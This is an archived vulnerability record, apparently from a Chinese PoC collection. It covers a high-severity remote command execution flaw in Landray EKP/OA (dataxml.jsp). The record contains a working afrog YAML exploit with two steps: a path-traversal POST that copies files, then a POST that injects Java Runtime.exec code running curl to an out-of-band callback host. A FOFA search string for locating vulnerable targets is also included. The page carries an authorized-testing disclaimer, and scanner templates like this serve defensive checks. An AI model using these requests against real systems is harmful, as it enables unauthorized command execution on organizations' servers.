---
title: 'landray-dataxml-jsp-rce: 蓝凌OA dataxml.jsp 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-dataxml-jsp-rce.yaml
biupoc_url: https://poc.biu.life/ti/aibqeI9i2xydxALEGcfmFSq2AFfi2OQ83AokQ4WDCT8wkTHgsrtU12we1vq156mjnK_hwF36B-98bggqYf30K489WZGa2Ur2cMw9fKpM9FlS-kZknZHaernx
references:
- https://stack.chaitin.com/vuldb/detail/a90c5469-9717-478f-a315-791d8e251264
- https://rivers.chaitin.cn/vuldb/a90c5469-9717-478f-a315-791d8e251264
- https://blog.csdn.net/LiangYueSec/article/details/140541548
- https://jiushill.github.io/posts/980cff8b.html
- https://github.com/dk47os3r/Landray-OA-RCE
- https://cn-sec.com/archives/3026864.html
- https://avd.aliyun.com/detail?id=AVD-2021-883469
- https://blog.csdn.net/LongL_GuYu/article/details/140599529
- https://www.lmboke.com/archives/lan-ling-oalou-dong-li-yong-zong-jie
- https://github.com/bingpo/LandrayExploit
- https://zone.ci/aliyun/ali_nonvd/243751.html
---

# landray-dataxml-jsp-rce: 蓝凌OA dataxml.jsp 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/aibqeI9i2xydxALEGcfmFSq2AFfi2OQ83AokQ4WDCT8wkTHgsrtU12we1vq156mjnK_hwF36B-98bggqYf30K489WZGa2Ur2cMw9fKpM9FlS-kZknZHaernx) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

蓝凌OA dataxml.jsp 存在远程命令执行漏洞fofa: app="Landray-OA系统"

## PoC

```yaml
id: landray-dataxml-jsp-rce

info:
  name: 蓝凌OA dataxml.jsp 远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |-
    蓝凌OA dataxml.jsp 存在远程命令执行漏洞
    fofa: app="Landray-OA系统"
  reference:
    - https://cn-sec.com/archives/3026864.html
  tags: Landray,ekp,rce
  created: 2025/1/16

set:
  oob: oob()
  oobHTTP: oob.HTTP
  hostname: request.url.host

rules:
  r0:
    request:
      method: POST
      path: /sys/ui/sys_ui_component/sysUiComponent.do
      headers:
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryL7ILSpOdIhIIvL51
        X-Requested-With: XMLHttpRequest
      body: |
        ------WebKitFormBoundaryL7ILSpOdIhIIvL51
        Content-Disposition:form-data;name="method"

        replaceExtend
        ------WebKitFormBoundaryL7ILSpOdIhIIvL51
        Content-Disposition:form-data;name="extendId"

        ../../../../resource/help/km/review/
        ------WebKitFormBoundaryL7ILSpOdIhIIvL51
        Content-Disposition:form-data;name="folderName"

        ../../../ekp/sys/common
        ------WebKitFormBoundaryL7ILSpOdIhIIvL51--
    expression: response.status == 200 && "1".bmatches(response.body)
  r1:
    request:
      method: POST
      path: /resource/help/kms/knowledge/dataxml.jsp
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        s_bean=ruleFormulaValidate&script=try {String cmd = "curl+{{oobHTTP}}";Process child = Runtime.getRuntime().exec(cmd);} catch (IOException e) {System.err.println(e);}
    expression: response.status == 200 && oobCheck(oob, oob.ProtocolHTTP, 3)

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_landray-dataxml-jsp-rce-蓝凌oa-dataxml-jsp-远程命令执行漏洞.yaml`](../../pocs/2025/2025_landray-dataxml-jsp-rce-蓝凌oa-dataxml-jsp-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-dataxml-jsp-rce.yaml
- https://stack.chaitin.com/vuldb/detail/a90c5469-9717-478f-a315-791d8e251264
- https://rivers.chaitin.cn/vuldb/a90c5469-9717-478f-a315-791d8e251264
- https://blog.csdn.net/LiangYueSec/article/details/140541548
- https://jiushill.github.io/posts/980cff8b.html
- https://github.com/dk47os3r/Landray-OA-RCE
- https://cn-sec.com/archives/3026864.html
- https://avd.aliyun.com/detail?id=AVD-2021-883469
- https://blog.csdn.net/LongL_GuYu/article/details/140599529
- https://www.lmboke.com/archives/lan-ling-oalou-dong-li-yong-zong-jie
- https://github.com/bingpo/LandrayExploit
- https://zone.ci/aliyun/ali_nonvd/243751.html
